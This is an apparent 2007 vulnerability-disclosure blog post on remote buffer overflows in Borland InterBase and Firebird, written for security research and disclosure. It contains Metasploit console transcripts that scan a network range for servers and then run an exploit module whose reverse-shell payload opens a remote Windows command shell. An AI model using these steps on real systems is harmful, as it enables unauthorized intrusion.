---
authors:
  - rcvalle
date: 2007-10-03
categories:
  - Security
tags:
  - exploit development
  - metasploit framework
  - vulnerability research
updated: 2007-10-03
---

# Multiple Buffer Overflows in Borland InterBase and Firebird

We found about 20 remote stack-based buffer overflows across all versions of
Borland InterBase, several of which also affect Firebird Relational Database.

<!-- more -->

We discovered these vulnerabilities while auditing Borland InterBase to develop
an exploit module for an earlier InterBase buffer overflow published by
TippingPoint.

Finding no security email address for Borland/CodeGear or the Firebird project,
we reported the vulnerabilities through their bug trackers. Borland/CodeGear
asked us to email their support address and sent no further response. The
Firebird developers did not reply either, although they fixed the
vulnerabilities in the latest Firebird release. Borland has not patched any of
these vulnerabilities, leaving all InterBase versions, including the latest
release, vulnerable.

We then published [advisories][1], [exploit modules][2] for several of these
vulnerabilities, and an [auxiliary scanner module][3] for Metasploit Framework
3.

The auxiliary scanner module scans an address range for running InterBase and
Firebird instances. It retrieves the server version and implementation from the
InterBase Services Manager so you can identify the exact exploit target:

```
msf > use auxiliary/scanner/misc/ib_service_mgr_info
msf auxiliary(ib_service_mgr_info) > set RHOSTS 192.168.213.0/24
RHOSTS => 192.168.213.0/24
msf auxiliary(ib_service_mgr_info) > run
[*] Trying 192.168.213.0
[*] Trying 192.168.213.1
[*] Trying 192.168.213.2
...
[*] Trying 192.168.213.132
IP Address: 192.168.213.132
Version of the InterBase server: WI-V6.0.1.0
Implementation of the InterBase server: InterBase/x86/Windows NT

...
[*] Trying 192.168.213.253
[*] Trying 192.168.213.254
[*] Trying 192.168.213.255
[*] Auxiliary module execution completed
msf auxiliary(ib_service_mgr_info) >
```

With that version information, select the matching target in one of our exploit
modules:

```
msf auxiliary(ib_service_mgr_info) > use windows/misc/ib_isc_attach_database
msf exploit(ib_isc_attach_database) > set RHOST 192.168.213.132
RHOST => 192.168.213.132
msf exploit(ib_isc_attach_database) > set LHOST 192.168.0.4
LHOST => 192.168.0.4
msf exploit(ib_isc_attach_database) > set PAYLOAD windows/shell_reverse_tcp
PAYLOAD => windows/shell_reverse_tcp
msf exploit(ib_isc_attach_database) > show targets

Exploit targets:

   Id  Name
   --  ----
   0   Brute Force
   1   Borland InterBase WI-V8.1.0.257
   2   Borland InterBase WI-V8.0.0.123
   3   Borland InterBase WI-V7.5.0.129 WI-V7.5.1.80
   4   Borland InterBase WI-V7.0.1.1
   5   Borland InterBase WI-V6.5.0.28
   6   Borland InterBase WI-V6.0.1.6
   7   Borland InterBase WI-V6.0.0.627 WI-V6.0.1.0 WI-O6.0.1.6 WI-O6.0.2.0
   8   Borland InterBase WI-V5.5.0.742
   9   Borland InterBase WI-V5.1.1.680
   10  Debug


msf exploit(ib_isc_attach_database) > set TARGET 7
TARGET => 7
msf exploit(ib_isc_attach_database) > exploit
[*] Started reverse handler
[*] Command shell session 1 opened (192.168.0.4:4444 -> 192.168.0.4:33891)

Microsoft Windows XP [versão 5.1.2600]
(C) Copyright 1985-2001 Microsoft Corp.

C:\WINDOWS\system32>
```

Target `0` (`Brute Force`) assumes `ibguard` or `fbguard` is running and tries
each target in order:

```
msf exploit(ib_isc_attach_database) > set TARGET 0
TARGET => 0
msf exploit(ib_isc_attach_database) > exploit
[*] Started reverse handler
[*] Brute forcing with 10 possible targets
[*] Trying target Borland InterBase WI-V8.1.0.257...
[*] Trying target Borland InterBase WI-V8.0.0.123...
[*] Trying target Borland InterBase WI-V7.5.0.129 WI-V7.5.1.80...
[*] Trying target Borland InterBase WI-V7.0.1.1...
[*] Trying target Borland InterBase WI-V6.5.0.28...
[*] Trying target Borland InterBase WI-V6.0.1.6...
[*] Trying target Borland InterBase WI-V6.0.0.627 WI-V6.0.1.0 WI-O6.0.1.6 WI-O6.0.2.0...
[*] Command shell session 2 opened (192.168.0.4:4444 -> 192.168.0.4:33942)

Microsoft Windows XP [versão 5.1.2600]
(C) Copyright 1985-2001 Microsoft Corp.

C:\WINDOWS\system32>
```

[1]: ../../advisories.md
[2]: ../../exploits.md
[3]: https://github.com/risesecurity/metasploit/raw/HEAD/modules/auxiliary/scanner/misc/ib_service_mgr_info.rb
